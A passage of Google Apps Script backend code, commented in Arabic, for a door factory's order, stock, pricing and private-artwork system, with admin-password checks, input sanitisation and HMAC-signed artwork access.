        // السطر الملخّص مش موجود: تنظيف أصناف فاضلة من حذف قديم (نفس أمان الإعادة)
        var shIDO = sheet_(SHEET_ITEMS, HEAD_ITEMS);
        var nDO = clearItemRows_(shIDO, e.parameter.id);
        if (!nDO) return reply({ ok: false, error: 'الطلب مش موجود' }, cb);
        return reply({ ok: true, id: e.parameter.id, alreadyGone: true }, cb);
      } finally {
        try { lockDO.releaseLock(); } catch (eDO) {}
      }
    }

    // استرجاع طلب من أرشيف المحذوف (v377) — بيرجع للطلبات النشطة بنفس حالته
    if (action === 'restoreDeleted') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var lockRD = LockService.getScriptLock();
      try {
        perfWait_(lockRD,15000);
        var shRD = sheet_(SHEET_ORDERS, HEAD_ORDERS);
        var rRD = findRow_(shRD, e.parameter.id);
        if (rRD < 0) return reply({ ok: false, error: 'الطلب مش موجود' }, cb);
        var delAtRD = String(shRD.getRange(rRD, COL_DELETED_AT).getValue() || '');
        if (!delAtRD) return reply({ ok: false, error: 'الطلب مش في أرشيف المحذوف' }, cb);
        var prevRD = String(shRD.getRange(rRD, COL_DEL_PREV).getValue() || '') || String(shRD.getRange(rRD, COL_STATUS).getValue() || '');
        // الرصيد كان رجع وقت الحذف — بيتخصم تاني (نفس قاعدة الرجوع من الإلغاء)
        if (prevRD !== 'Delivered' && prevRD !== 'Cancelled') adjustStockForOrderId_(e.parameter.id, -1);
        shRD.getRange(rRD, COL_ARCHIVED).setValue('N');
        shRD.getRange(rRD, COL_ARCHIVED_AT).setValue('');
        shRD.getRange(rRD, COL_DELETED_AT).setValue('');
        shRD.getRange(rRD, COL_DEL_PREV).setValue('');
        return reply({ ok: true, id: e.parameter.id, status: String(shRD.getRange(rRD, COL_STATUS).getValue() || '') }, cb);
      } finally {
        try { lockRD.releaseLock(); } catch (eRD2) {}
      }
    }

    // مسح يدوي فوري للأرشيف اللي عدّى ٣٠ يوم — وبيشتغل تلقائي مرة في اليوم من archiveMaintenance_
    if (action === 'purgeArchive') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var lockPA = LockService.getScriptLock();
      try {
        perfWait_(lockPA,20000);
        var resPA = purgeOldArchived_();
        return reply({ ok: true, purged: resPA.purged, skippedNoDate: resPA.skippedNoDate, skippedOld: resPA.skippedOld }, cb);
      } finally {
        try { lockPA.releaseLock(); } catch (ePA) {}
      }
    }

    // مسح كل الطلبات اللي حالتها "تم التسليم" دفعة واحدة (تنظيف دوري) — من زرار "🗑️ مسح المسلّم"
    if (action === 'deleteDelivered') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var lockDD = LockService.getScriptLock();
      try {
        perfWait_(lockDD,15000);
        var shDD = sheet_(SHEET_ORDERS, HEAD_ORDERS);
        var lastDD = shDD.getLastRow();
        var deletedIds = [], deletedPairs327 = [];
        if (lastDD >= 2) {
          var valsDD = shDD.getRange(2, 1, lastDD - 1, HEAD_ORDERS.length).getValues();
          // من الآخر للأول عشان مسح صف ميغيّرش أرقام الصفوف اللي لسه هنمسحها،
          // وبالكتل المتجاورة بدل صف صف (نداء واحد بدل عشرات)
          var iDD = valsDD.length - 1;
          while (iDD >= 0) {
            if (String(valsDD[iDD][COL_STATUS - 1]) !== 'Delivered') { iDD--; continue; }
            var endDD = iDD;
            while (iDD >= 0 && String(valsDD[iDD][COL_STATUS - 1]) === 'Delivered') {
              deletedIds.push(String(valsDD[iDD][0]));
              deletedPairs327.push([String(valsDD[iDD][0]), String(valsDD[iDD][4] || '')]);
              iDD--;
            }
            var startDD = iDD + 1;
            shDD.deleteRows(startDD + 2, endDD - startDD + 1);
          }
        }
        var shIDD = sheet_(SHEET_ITEMS, HEAD_ITEMS);
        if (deletedIds.length) clearItemRowsMany_(shIDD, deletedIds);
        recordDeleted327_(deletedPairs327);
        return reply({ ok: true, count: deletedIds.length, ids: deletedIds }, cb);
      } finally {
        try { lockDD.releaseLock(); } catch (eDD) {}
      }
    }

    // كل الطلبات + أصنافها مرة واحدة — لتقرير الـ PDF الشامل في شاشة المصنع (بدل ما نجيب كل طلب لوحده)
    if (action === 'listWithItems') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var shLW = sheet_(SHEET_ORDERS, HEAD_ORDERS);
      var rowsLW = readOrderRows_(shLW);   // نفس الحكاية — من غير الأعمدة التقيلة
      // ⚠️ الأصناف كانت بتتجمّع لكل طلب في الشيت — حتى الطلبات المؤرشفة اللي
      // التقرير أصلًا بيستبعدها. يعني بناء وذاكرة على الفاضي بيكبروا مع كل طلب
      // قديم. دلوقتي بنحدّد الطلبات المطلوبة الأول ونجمّع أصنافها هي بس.
      // نفس القاعدة القديمة بالظبط: من غير archived=1 بنستبعد المؤرشف،
      // ومع archived=1 بنرجّع كل حاجة.
      var wantLW = {};
      var withArchLW = String(e.parameter.archived || '') === '1';
      for (var kLW = 0; kLW < rowsLW.length; kLW++) {
        var archLW = String(rowsLW[kLW][COL_ARCHIVED - 1] || '') === 'Y';
        if (archLW && !withArchLW) continue;
        wantLW[String(rowsLW[kLW][0])] = true;
      }
      var shILW = sheet_(SHEET_ITEMS, HEAD_ITEMS);
      var lastILW = shILW.getLastRow();
      var itemsByIdLW = {};
      if (lastILW >= 2) {
        var valsILW = shILW.getRange(2, 1, lastILW - 1, HEAD_ITEMS.length).getValues();
        for (var iILW = 0; iILW < valsILW.length; iILW++) {
          var oidLW = String(valsILW[iILW][0]);
          if (!wantLW[oidLW]) continue;              // طلب مش في التقرير — مالوش لازمة
          if (!itemsByIdLW[oidLW]) itemsByIdLW[oidLW] = [];
          itemsByIdLW[oidLW].push({
            type:     valsILW[iILW][3],
            title:    valsILW[iILW][4],
            code:     valsILW[iILW][5],
            size:     valsILW[iILW][6],
            included: valsILW[iILW][7],
            unit:     valsILW[iILW][9],
            qty:      valsILW[iILW][10],
            avail:    valsILW[iILW][13] !== 'N',
            frame:    valsILW[iILW][14] || '',
            dbror:    valsILW[iILW][15] || '',
            frameHeight: valsILW[iILW][16] || '',
            width:    valsILW[iILW][17] || '',
            produced: Number(valsILW[iILW][18]) || 0,
            doorHeight: valsILW[iILW][19] || '',
            milling:  valsILW[iILW][8],
            forDoorWidth: valsILW[iILW][20] || '',
            itemNote: valsILW[iILW][21] || '',
            received: Number(valsILW[iILW][24]) || 0,   // «المستلم» (COL_ITEM_RECEIVED)
            printArt: valsILW[iILW][22]||'',
            engraveArt: valsILW[iILW][23]||'',
          });
        }
      }
      var outLW = [];
      for (var jLW = 0; jLW < rowsLW.length; jLW++) {
        var isArchLW = String(rowsLW[jLW][COL_ARCHIVED - 1] || '') === 'Y';
        if (isArchLW && !withArchLW) continue;   // المؤرشف مايظهرش في التقارير افتراضيًا
        var idLW = String(rowsLW[jLW][0]);
        outLW.push({
          id:        idLW,
          date:      fmtDate_(rowsLW[jLW][1]),
          dist:      rowsLW[jLW][3],
          phone:     String(rowsLW[jLW][4] || '').replace(/^'/, ''),
          region:    rowsLW[jLW][5],
          warehouse: rowsLW[jLW][6],
          status:    rowsLW[jLW][10],
          customer:  rowsLW[jLW][COL_CUSTOMER - 1] || '',
          customerPhone: String(rowsLW[jLW][COL_CUST_PHONE - 1] || '').replace(/^'/, ''),
          customerRegion: rowsLW[jLW][COL_CUST_REGION - 1] || '',
          artCompletedAt: artDateMs_(rowsLW[jLW][COL_ART_COMPLETED-1]),
          artPurgedAt: artDateMs_(rowsLW[jLW][COL_ART_PURGED-1]),
          ordNote:   rowsLW[jLW][COL_ORDNOTE  - 1] || '',
          replacesId: rowsLW[jLW][COL_REPLACES - 1] || '',
          displayNo: rowsLW[jLW][COL_DISPLAY_NO - 1] || '',
          editCount: rowsLW[jLW][COL_EDIT_COUNT - 1] || 0,
          editedAt: fmtDate_(rowsLW[jLW][COL_EDITED_AT - 1]),
          due: fmtDate_(rowsLW[jLW][COL_DUE - 1]),
          items:     itemsByIdLW[idLW] || []
        });
      }
      return reply({ ok: true, orders: outLW }, cb);
    }

    /* ---------- أسعار الكتالوج ----------
       الأسعار كانت متخزّنة في متصفح المصنع بس (localStorage). يعني لما المصنع
       يعدّل سعر، الموزّعين كلهم يفضلوا شايفين السعر القديم المكتوب جوّه التطبيق
       لحد ما تترفع نسخة جديدة منه. دلوقتي الشيت هو المصدر الواحد للأسعار:
       المصنع بيكتب فيه بكلمة السر، وكل الأجهزة بتقرا منه. */

    // القراية مفتوحة من غير كلمة سر — الأسعار أصلًا مكتوبة جوّه التطبيق نفسه
    if (action === 'prices') {
      var shPR = sheet_(SHEET_PRICES, HEAD_PRICES);
      if (shPR.getLastRow() < 2) return reply({ ok: true, prices: null, at: '' }, cb);
      var rowPR = shPR.getRange(2, 1, 1, 2).getValues()[0];
      var rawPR = String(rowPR[0] || '').trim();
      if (!rawPR) return reply({ ok: true, prices: null, at: '' }, cb);
      var objPR = null;
      try { objPR = JSON.parse(rawPR); }
      catch (ePR) { return reply({ ok: false, error: 'الأسعار المتخزّنة مش مقروءة' }, cb); }
      return reply({ ok: true, prices: objPR, at: fmtDate_(rowPR[1]) }, cb);
    }

    // الكتابة بكلمة سر المصنع بس
    if (action === 'setPrices') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var payloadPR = String(e.parameter.payload || '').trim();
      if (!payloadPR) return reply({ ok: false, error: 'مفيش أسعار مبعوتة' }, cb);
      // لازم تكون كائن JSON — كده الخانة عمرها ما تبدأ بـ = أو + فتتقري كمعادلة
      if (payloadPR.charAt(0) !== '{') return reply({ ok: false, error: 'شكل الأسعار مش صحيح' }, cb);
      // نتأكد إنها JSON صالح قبل ما نكتبها — عشان مانخزّنش حاجة تكسر كل الأجهزة
      try { JSON.parse(payloadPR); }
      catch (eSP) { return reply({ ok: false, error: 'شكل الأسعار مش صحيح' }, cb); }

      var lockPR = LockService.getScriptLock();
      try {
        perfWait_(lockPR,15000);
        var shSP = sheet_(SHEET_PRICES, HEAD_PRICES);
        // صف واحد بس — الأسعار الحالية. القديم بيتكتب فوقه.
        if (shSP.getLastRow() < 2) shSP.appendRow([payloadPR, new Date()]);
        else shSP.getRange(2, 1, 1, 2).setValues([[payloadPR, new Date()]]);
        return reply({ ok: true }, cb);
      } finally {
        try { lockPR.releaseLock(); } catch (ePR2) {}
      }
    }

    // أرصدة المخزن — متاحة للعميل من غير كلمة سر عشان يشوف المتوفر
    if (action === 'stock') {
      var shST = sheet_(SHEET_STOCK, HEAD_STOCK);
      var lastST = shST.getLastRow();
      var outST = [];
      if (lastST >= 2) {
        var valsST = shST.getRange(2, 1, lastST - 1, HEAD_STOCK.length).getValues();
        for (var iST = 0; iST < valsST.length; iST++) {
          var codeST = doorCode_(valsST[iST][0]);   // الكود القديم بيترجع بالجديد
          if (!codeST) continue;
          outST.push({
            code: codeST,
            size: String(valsST[iST][1] || '').trim(),
            qty:  Number(valsST[iST][2]) || 0
          });
        }
      }
      return reply({ ok: true, stock: outST }, cb);
    }

    // تحديث رصيد صنف واحد (كود + مقاس) — من شاشة المصنع بكلمة السر
    if (action === 'setStock') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var lockSS = LockService.getScriptLock();
      try {
        perfWait_(lockSS,15000);
        var shSS = sheet_(SHEET_STOCK, HEAD_STOCK);
        var codeSS = doorCode_(e.parameter.code);
        var sizeSS = String(e.parameter.size || '').trim();
        var qtySS  = Math.max(0, Math.round(Number(e.parameter.qty) || 0));
        if (!codeSS) return reply({ ok: false, error: 'الكود ناقص' }, cb);

        var lastSS = shSS.getLastRow();
        var foundSS = -1;
        if (lastSS >= 2) {
          var rowsSS = shSS.getRange(2, 1, lastSS - 1, 2).getValues();
          for (var jSS = 0; jSS < rowsSS.length; jSS++) {
            if (doorCode_(rowsSS[jSS][0]) === codeSS &&
                String(rowsSS[jSS][1]).trim() === sizeSS) { foundSS = jSS + 2; break; }
          }
        }
        if (foundSS > 0) {
          shSS.getRange(foundSS, COL_STOCK_QTY).setValue(qtySS);
          shSS.getRange(foundSS, COL_STOCK_UPDATED).setValue(new Date());
        } else {
          shSS.appendRow([codeSS, sizeSS, qtySS, new Date()]);
        }
        return reply({ ok: true, code: codeSS, size: sizeSS, qty: qtySS }, cb);
      } finally {
        try { lockSS.releaseLock(); } catch (eSS) {}
      }
    }

    return reply({ ok: false, error: 'Unknown action' }, cb);

  } catch (err) {
    logError_(err);
    return reply({ ok: false, error: String(err) }, cb);
  }
}

/* ============================================================
   الكتابة في الشيت
   ============================================================ */
function saveOrder_(o) {
  assertLegacySubmission294_(o.id);
  v408AuditTotal_(o, o.items || []);   // v408: الإجمالي يتقابل مع البنود
  validateOrderArtwork_(o);
  var when  = o.ts ? new Date(o.ts) : new Date();
  var dateS = Utilities.formatDate(when, TZ, 'yyyy-MM-dd');
  var timeS = Utilities.formatDate(when, TZ, 'HH:mm');

  var items = o.items || [];
  var qty = 0;   // أبواب وإكسسوارات بس — العيدان ليها عمود لوحدها
  var rods = 0;
  for (var i = 0; i < items.length; i++) {
    var k = items[i].kind;
    // بنود الخدمة (قص/تدعيم) تسعير مش قطع بتتصنّع — مابتتعدّش في عدد القطع
    if (isServiceCode_(items[i].code)) continue;
    if (k === 'frame' || k === 'bror') rods += (items[i].isSet ? (Number(items[i].qty)||0)*3 : Number(items[i].qty) || 0);
    else qty += Number(items[i].qty) || 0;
  }

  // ---- سطر الملخّص ----
  var shO = sheet_(SHEET_ORDERS, HEAD_ORDERS);

  // لو الطلب اتبعت مرتين بالغلط، بنحدّث السطر القديم بدل ما نكرّره
  var existing = findRow_(shO, o.id);
  var rowO = [
    o.id,
    dateS,
    timeS,
    sanitizeCell_(o.name || ''),
    "'" + (o.phone || ''),   // الفاصلة العليا بتخلي الرقم نص عشان الصفر ما يتقصّش
    o.region || '',
    warehouseEn_(o.warehouse),
    qty,
    rods,
    Number(o.total) || 0,
    'New',
    '',            // ملاحظة المصنع — تتكتب بالإيد
    PRICE_NOTE,
    o.msg || '',
    '',                  // Status Updated — بيتحط وقت تغيير الحالة
    '',                  // Archived
    sanitizeCell_(o.customer || ''),    // صاحب الأوردر لو مختلف عن صاحب الجهاز
    sanitizeCell_(o.note || ''),        // ملاحظات العميل
    o.customerPhone || ''  // تليفون صاحب الأوردر لو مختلف عن صاحب الجهاز
  ];

  rowO = sanitizeRow_(rowO);   // كل خانة نصية تتنظّف من الصيغ قبل ما تدخل الشيت

  if (existing > 0) {
    // بنحافظ على الحالة والملاحظة اللي المصنع كتبها، ونحدّث الباقي بس
    var keep = shO.getRange(existing, COL_STATUS, 1, 2).getValues()[0];
    if (keep[0]) rowO[COL_STATUS - 1] = keep[0];
    if (keep[1]) rowO[COL_NOTE   - 1] = keep[1];
    shO.getRange(existing, 1, 1, rowO.length).setValues([rowO]);
  } else {
    shO.appendRow(rowO);
  }

  // عمود "Replaces Order" (٢١) بيتكتب لوحده — عشان الرينج اللي فوق (rowO.length = ١٩ عمود)
  // منلمسش عمود Superseded (٢٠) اللي بيتحط بمنطق تاني في cancelOrder
  var rowIdxRepl = existing > 0 ? existing : shO.getLastRow();
  shO.getRange(rowIdxRepl, COL_REPLACES).setValue(sanitizeCell_(o.replacesId || ''));
  // عنوان صاحب الأوردر (عمود ٢٦) — بيتكتب لوحده زي Replaces Order عشان رينج rowO الأساسي ميتغيّرش
  shO.getRange(rowIdxRepl, COL_CUST_REGION).setValue(sanitizeCell_(o.customerRegion || ''));

  // رقم الطلب "العادي" (Display No) + عدد مرات التعديل:
  // لو ده تعديل وجالنا رقم موروث من الطلب القديم (o.displayNo) بنستخدمه زي ما هو ونزوّد عداد التعديل،
  // ولو طلب جديد بالكامل بنطلب رقم تسلسلي جديد من nextOrderDisplayNo_.
  var displayNo = o.displayNo ? Number(o.displayNo) : 0;
  var editCount = Number(o.editCount) || 0;
  // ⚠️ باج: الطلب اللي اتبعت تاني (إعادة إرسال أو محاولة من طابور الانتظار) كان
  // بياخد رقم تسلسلي جديد كل مرة. ده بيحصل بجد: الطلب الكبير بيتبعت بـ POST
  // والرد مش بيوصل للتطبيق، فالتطبيق ما يعرفش الرقم ويعيد الإرسال من غيره —
  // فالرقم اللي المصنع شايفه على الورق يتغيّر، وأرقام بتتحرق على الفاضي.
  // الصف موجود خلاص وله رقم، فبناخد رقمه هو.
  if (!displayNo && existing > 0) {
    var oldNo = shO.getRange(existing, COL_DISPLAY_NO, 1, 2).getValues()[0];
    if (Number(oldNo[0])) {
      displayNo = Number(oldNo[0]);
      if (!editCount) editCount = Number(oldNo[1]) || 0;
    }
  }
  if (!displayNo) {
    displayNo = nextOrderDisplayNo_(shO);
    editCount = 0;
  }
  shO.getRange(rowIdxRepl, COL_DISPLAY_NO, 1, 2).setValues([[displayNo, editCount]]);
  // تاريخ التعديل: بيتكتب بس لو ده تعديل فعلي (editCount > 0) وجالنا تاريخ من التطبيق
  if (editCount > 0 && o.editedAt) {
    shO.getRange(rowIdxRepl, COL_EDITED_AT).setValue(sanitizeCell_(String(o.editedAt)));
  }

  // ---- ميعاد التسليم ----
  // الطلب الجديد: اللي جه من التطبيق، وإلا تاريخ الطلب + ١٤ يوم.
  // الطلب اللي بدل تعديل: بياخد ميعاد الطلب القديم (المصنع يمكن يكون عدّله).
  // إعادة إرسال لطلب موجود: ما نكتبش فوق ميعاد المصنع غير لو الخانة فاضية.
  var dueNow = existing > 0 ? fmtDate_(shO.getRange(rowIdxRepl, COL_DUE).getValue()) : '';
  var dueS = dueNow;
  if (!dueS) {
    if (o.replacesId) {
      var rOld = findRow_(shO, o.replacesId);
      if (rOld > 0) dueS = fmtDate_(shO.getRange(rOld, COL_DUE).getValue());
    }
    if (!dueS) dueS = cleanIsoDate_(o.dueDate);
    if (!dueS) dueS = addDaysIso_(dateS, DUE_DEFAULT_DAYS_);
    shO.getRange(rowIdxRepl, COL_DUE).setValue(dueS);
  }

  // ---- سطور التفاصيل ----
  var shI = sheet_(SHEET_ITEMS, HEAD_ITEMS);
  clearItemRows_(shI, o.id);   // لو الطلب اتحدّث، بنمسح سطوره القديمة الأول

  var lines = [];
  for (var j = 0; j < items.length; j++) {
    var it = items[j];
    var isDoor = it.kind === 'door';

    var isRod = (it.kind === 'frame' || it.kind === 'bror');

    // الباب: سعره بس — الحلق اللي جاي معاه مواصفة من غير سعر.
    // الحلق والبرور الإضافي: بيتباعوا بالعود (2.15 م) والسعر سعر العود.
    var unitPrice = isDoor ? (Number(it.unitPrice) || 0) : (Number(it.price) || 0);
    // ⚠️ سعر العود المتوسط بقى بأربع خانات عشرية، فحاصل الضرب كان بيتكتب في
    // الشيت 7199.499999999999. الفلوس بالقرش — بنقرّب هنا وفي إعادة الحساب.
    var lineTotal = Math.round(unitPrice * (Number(it.qty) || 0) * 100) / 100;

    var type = isDoor ? 'Door'
             : (it.kind === 'frame' ? 'Frame'
             : (it.kind === 'bror'  ? 'Bror'
             : (it.kind === 'mabra' ? 'Mabra'
             : (it.kind === 'panel' ? 'Panel'
             : (it.kind === 'strip' ? 'Strip'
             : (it.kind === 'veneer' ? 'Veneer' : 'Accessory'))))));

    // ⚠️ السطر المدموج فيه أعواد بأطوال مختلفة (قوائم + عوارض). كتابة
    // 'rod 200cm' عليه بتكدب على ٣ أعواد من التسعة. بنكتب 'rods' من غير طول —
    // والأطوال مكتوبة في عمود المقاس (spec) بالتفصيل.
    var unit = isDoor ? 'door'
             : (it.isSet ? 'set'
             : (it.customSet ? 'rods'
             : (isRod ? ('rod ' + (it.rodCm || 220) + 'cm') : (it.unit || 'pc'))));

    lines.push([
      o.id,
      dateS,
      sanitizeCell_(o.name || ''),
      type,
      it.titleEn || it.title || '',            // النسخة الإنجليزية أولاً
      it.code || '',
      isDoor ? (it.sizeEn || it.sizeTxt || '') : (it.spec || ''),
      isDoor ? [ (it.frame ? it.frame + ' cm frame' + (it.frameHeight ? ' (h:' + it.frameHeight + 'cm)' : '') : ''),
                 (it.dbror ? 'bror ' + it.dbror : '') ]
               .filter(function(x){ return x; }).join(' + ')
               + ((it.frame || it.dbror) ? ' (included, no charge)' : '') : '',
      isDoor ? (it.millEn || '') : '',
      unit,
      Number(it.qty) || 0,
      unitPrice,
      lineTotal,
      'Y',
      isDoor ? (it.frame || '') : '',
      isDoor ? (it.dbror || '') : '',
      isDoor ? (it.frameHeight || '') : '',
      isDoor ? (it.w || '') : '',
      0,   // Produced Qty — يبدأ صفر لكل صنف جديد، وبيتحدّث بعدين من شاشة المصنع
      (isDoor || String(it.code||'') === CUT_SERVICE_CODE_) ? (it.doorHeight || '') : '',
      isRod ? (it.doorW || '') : '',      // الحلق/البرور ده لباب مقاس كام (اختياري)
      sanitizeCell_(it.note || ''),        // ملاحظة حرة على الصنف (اختياري)
      isDoor ? String(it.printArt || '') : '',
      isDoor ? String(it.engraveArt || '') : '',   // صورة الطباعة — كود ملف الدرايف (للأبواب المطبوعة بس)
      0   // Received Qty — يبدأ صفر لكل صنف جديد (COL_ITEM_RECEIVED)
    ]);
  }

  if (lines.length) {
    shI.getRange(shI.getLastRow() + 1, 1, lines.length, HEAD_ITEMS.length)
       .setValues(lines.map(sanitizeRow_));   // نفس التنظيف على كل سطر صنف
  }

  // ---- خصم الرصيد ----
  // بيتخصم بس لما الطلب يتكتب أول مرة (مش لو ده إعادة إرسال لنفس رقم الطلب بالغلط،
  // زي محاولة تانية بعد انقطاع نت — عشان الرصيد ما يتخصمش مرتين للطلب نفسه)
  if (existing < 0) {
    adjustStockForItems_(items, -1);
  }

  // إشعار للمالك بالطلب الجديد (تليجرام / واتساب CallMeBot / إيميل) — أول مرة بس، وأي عطل
  // فيه مايفشّلش الطلب أبدًا.
  if (existing < 0) {
    try { notifyNewOrder_(o, displayNo, editCount, qty, rods, dueS); } catch (eN) { logError_(eN); }
  }

  // v331: مراقبة فقط (كشف مش علاج). بتسجّل في ورقة Errors لو سعر باب أو إجمالي الطلب مش مطابق لورقة Prices.
  // مابترفضش ولا بتعدّل أي طلب، وأي عطل فيها مايأثرش على الطلب أبدًا.
  if (PRICE_AUDIT_331_) {
    try { priceAuditLog331_(o, items); } catch (eP) { }
  }

  return { displayNo: displayNo, editCount: editCount, due: dueS };
}


/* ============================================================
   v331 — مراقبة الأسعار (تسجيل فقط، بدون رفض ولا تصحيح)
   ============================================================ */
var PRICE_AUDIT_331_ = true;

// دالة نقية (بدون SpreadsheetApp) علشان تتجرّب: بترجّع مصفوفة تحذيرات نصية، وفاضية لو كله تمام.
// prices = الـJSON اللي في ورقة Prices ({dist:{sizes,hafrExtra,...}, showroom:{...}}) أو null.
function priceAudit331_(o, items, prices) {
  var warn = [];
  if (!o || !items || !items.length) return warn;
  var sum = 0, allowed = {}, haveList = false;
  var lists = prices && typeof prices === 'object' ? [prices.dist, prices.showroom] : [];
  for (var l = 0; l < lists.length; l++) {
    var L = lists[l];
    if (!L || !L.sizes) continue;
    var hafr = Number(L.hafrExtra) || 0;
    for (var k in L.sizes) {
      var v = Number(L.sizes[k]);
      if (isFinite(v) && v > 0) { allowed[v] = 1; allowed[v + hafr] = 1; haveList = true; }
    }
  }
  for (var i = 0; i < items.length; i++) {
    var it = items[i] || {};
    var isDoor = it.kind === 'door';
    var unit = isDoor ? Number(it.unitPrice) : Number(it.price);
    var qty = Number(it.qty);
    if (!isFinite(unit) || unit < 0) warn.push('سطر ' + (i + 1) + ': سعر غير صالح');
    if (!isFinite(qty) || qty <= 0) warn.push('سطر ' + (i + 1) + ': كمية غير صالحة');
    if (isFinite(unit) && isFinite(qty)) sum += Math.round(unit * qty * 100) / 100;
    if (isDoor && haveList && isFinite(unit) && !allowed[unit]) {
      warn.push('سطر ' + (i + 1) + ': سعر الباب ' + unit + ' مش في ورقة Prices');
    }
  }
  var total = Number(o.total);
  if (isFinite(total) && Math.abs(total - sum) > 0.5) {
    warn.push('إجمالي الطلب ' + total + ' مختلف عن مجموع السطور ' + (Math.round(sum * 100) / 100));
  }
  return warn;
}

function priceAuditLog331_(o, items) {
  var prices = null;
  try {
    var shPA = SpreadsheetApp.getActiveSpreadsheet().getSheetByName(SHEET_PRICES);
    if (shPA && shPA.getLastRow() >= 2) prices = JSON.parse(String(shPA.getRange(2, 1).getValue() || 'null'));
  } catch (eR) { prices = null; }
  var w = priceAudit331_(o, items, prices);
  if (w.length) logError_('PRICE_AUDIT order ' + String(o.id).slice(0, 40) + ': ' + w.slice(0, 5).join(' | '));
}

/* ============================================================
   إشعار الطلب الجديد
   بيتظبط من Project Settings ← Script Properties (من غير ما أي كلمة سر تتكتب في الكود):
   - تليجرام (الأفضل: إشعار فوري على الموبايل): TELEGRAM_TOKEN + TELEGRAM_CHAT_ID
   - واتساب عن طريق CallMeBot: CALLMEBOT_PHONE + CALLMEBOT_KEY
   - إيميل: NOTIFY_EMAIL
   أي قناة مش مظبوطة بتتخطّى بصمت. جرّب بتشغيل testNotify من المحرر (هيطلب صلاحيات أول مرة).
   ============================================================ */
/* v206 proposed private artwork storage. No Drive sharing or caller-supplied file IDs. */
function artRefValid_(ref){return /^pa_[a-f0-9]{32}$/.test(String(ref||''));}
function artOrderValid_(id){return /^[A-Za-z0-9_-]{1,60}$/.test(String(id||''));}
function artRegistryName_(orderId,ref){return 'registry_'+orderId+'_'+ref+'.json';}
function artFind__orig_(orderId,ref,readOnly){
  if(!artOrderValid_(orderId)||!artRefValid_(ref))return null;
  var folder;
  if(readOnly){var folderId=PropertiesService.getScriptProperties().getProperty('PRINT_PRIVATE_FOLDER_ID');if(!folderId)return null;folder=artFolderVerified_(folderId,'ART_FOLDER_NOT_PRIVATE');}
  else folder=artPrivateFolder_();
  var files=folder.getFilesByName(artRegistryName_(orderId,ref));
  if(!files.hasNext())return null;
  var f=files.next();
  if(f.isTrashed()||f.getSharingAccess()!==DriveApp.Access.PRIVATE||f.getViewers().length||f.getEditors().length)throw new Error('سجل التصميم غير متاح بشكل خاص');
  var bytes=f.getBlob();if(bytes.getBytes().length>8192)throw new Error('سجل التصميم غير صالح');
  var row=JSON.parse(bytes.getDataAsString('UTF-8'));
  if(!Array.isArray(row)||String(row[0])!==String(orderId)||String(row[1])!==String(ref)||!/^[a-f0-9]{64}$/.test(String(row[4]||'')))throw new Error('سجل التصميم غير صالح');
  return row;
}
function artHex_(bytes){return bytes.map(function(b){return ('0'+((b+256)%256).toString(16)).slice(-2);}).join('');}
function artMac_(key,text){return artHex_(Utilities.computeHmacSha256Signature(String(text),String(key),Utilities.Charset.UTF_8));}
function artEqual_(a,b){a=String(a||'');b=String(b||'');var diff=a.length^b.length;for(var i=0;i<Math.max(a.length,b.length);i++)diff|=(a.charCodeAt(i)||0)^(b.charCodeAt(i)||0);return diff===0;}
function artSigned_(row,action,p){
  if(!row||!/^\d{13}$/.test(String(p.ts||''))||Math.abs(Date.now()-Number(p.ts))>120000||!/^[a-f0-9]{32}$/.test(String(p.nonce||'')))return false;
  var expected=artMac_(row[4],[action,row[0],row[1],p.ts,p.nonce].join('|'));
  if(!artEqual_(expected,p.proof))return false;
  // A captured, short-lived signature is not a reusable design credential.
  var cache=CacheService.getScriptCache(),key='art_nonce_'+p.nonce;
  if(cache.get(key))return false;cache.put(key,'1',180);return true;
}
/* v71c: request-scoped dedup of the private-folder privacy check. NOT a cross-request cache:
   the memo is cleared at the start of every doGet/doPost and expires after 10 s, so a permission change is
   always seen by the next request. Every file-level check (trashed, sharing, viewers, editors, parent) still runs every time. */
var _artReq_={t:0,id:'',folder:null};
function artReqReset_(){_artReq_={t:Date.now(),id:'',folder:null};}
// Returns the verified-private folder; verifies (3 Drive calls) at most once per request. Throws if not private.
function artFolderVerified_(id,errMsg){var m=_artReq_;if(m.folder&&m.id===id&&Date.now()-m.t<10000)return m.folder;
  var folder=DriveApp.getFolderById(id);
  if(folder.getSharingAccess()!==DriveApp.Access.PRIVATE||folder.getViewers().length||folder.getEditors().length)throw new Error(errMsg);
  m.id=id;m.folder=folder;return folder;}
function artPrivateFolder__orig_(){
  var props=PropertiesService.getScriptProperties(),id=props.getProperty('PRINT_PRIVATE_FOLDER_ID');
  if(!id){var created=DriveApp.createFolder('WPC Private Order Artwork');id=created.getId();props.setProperty('PRINT_PRIVATE_FOLDER_ID',id);}
  return artFolderVerified_(id,'مجلد صور الطباعة يجب أن يظل خاصًا بحساب المصنع');
}
function artDecode_(data,maxBytes){
  var m=/^data:(image\/(?:png|jpeg|webp));base64,([A-Za-z0-9+/=]+)$/.exec(String(data||''));
  if(!m||m[2].length>Math.ceil(maxBytes/3)*4+8)throw new Error('صورة الطباعة غير صالحة أو أكبر من المسموح');
  var bytes=Utilities.base64Decode(m[2]);if(!bytes.length||bytes.length>maxBytes)throw new Error('حجم صورة الطباعة أكبر من المسموح');
  // Check magic bytes, not only the supplied MIME header.
  var sig=bytes.slice(0,12).map(function(b){return (b+256)%256;});
  var valid=m[1]==='image/jpeg'?sig[0]===255&&sig[1]===216&&sig[2]===255:
    m[1]==='image/png'?sig[0]===137&&sig[1]===80&&sig[2]===78&&sig[3]===71&&sig[4]===13&&sig[5]===10&&sig[6]===26&&sig[7]===10:
    sig[0]===82&&sig[1]===73&&sig[2]===70&&sig[3]===70&&sig[8]===87&&sig[9]===69&&sig[10]===66&&sig[11]===80;
  if(!valid)throw new Error('محتوى ملف الطباعة ليس صورة صالحة');return {mime:m[1],bytes:bytes};
}
function uploadPrintPrivate__orig_(b){
